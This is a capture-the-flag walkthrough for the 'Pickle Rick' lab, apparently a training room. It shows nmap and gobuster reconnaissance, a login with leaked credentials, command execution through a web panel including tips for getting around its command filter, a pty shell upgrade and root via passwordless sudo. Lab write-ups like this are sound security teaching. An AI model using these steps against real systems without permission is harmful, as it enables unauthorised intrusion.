# Pickle Rick — Walkthrough

**Difficulty:** Easy | **Category:** Web Exploitation / Linux Privesc

## Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
```
Ports 22 (SSH) and 80 (HTTP/Apache) open.

## Enumeration
```bash
curl -s http://<TARGET_IP>/robots.txt
```
Returns the first flag in plaintext.

View-source on the index page — an HTML comment discloses a username hint.

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
Finds `/login.php`.

## Gaining Access
Log in with the disclosed username and the `robots.txt` string as password.

Post-login, a "Command Panel" executes shell commands as `www-data` (some binaries filtered — use `head`/`less` or encoding tricks if `cat`/`ls` are blocked).

```
ls /home/rick
cat /home/rick/second ingredients
```
Second flag retrieved.

Stabilize a shell (reverse shell payload through the command panel, or upgrade a raw connection):
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

## Privilege Escalation
```bash
sudo -l
```
Shows passwordless `sudo` rights.
```bash
sudo su
cat /root/3rd ingredients
```
Third flag retrieved — root achieved.
